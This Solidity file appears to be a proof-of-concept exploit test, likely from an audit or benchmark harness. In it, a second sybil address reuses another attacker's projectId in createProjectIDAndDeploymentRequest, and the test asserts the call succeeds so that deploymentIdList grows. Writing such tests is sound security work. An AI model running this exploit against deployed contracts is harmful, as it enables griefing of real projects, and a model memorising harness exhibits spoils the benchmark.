// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address a1 = address(0xB0B1);
        address a2 = address(0xB0B2);
        _attacker(a1);
        _attacker(a2);

        // First attacker creates the project + deployment request.
        vm.prank(a1);
        blueprint.createProjectIDAndDeploymentRequest(projectId, "proposal", "url");

        // Sybil attacker tries to append another request to the same projectId.
        vm.prank(a2);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                projectId,
                "proposal",
                "url"
            )
        );
        assertTrue(ok, "second sybil call should succeed to grow deploymentIdList");
    }
}
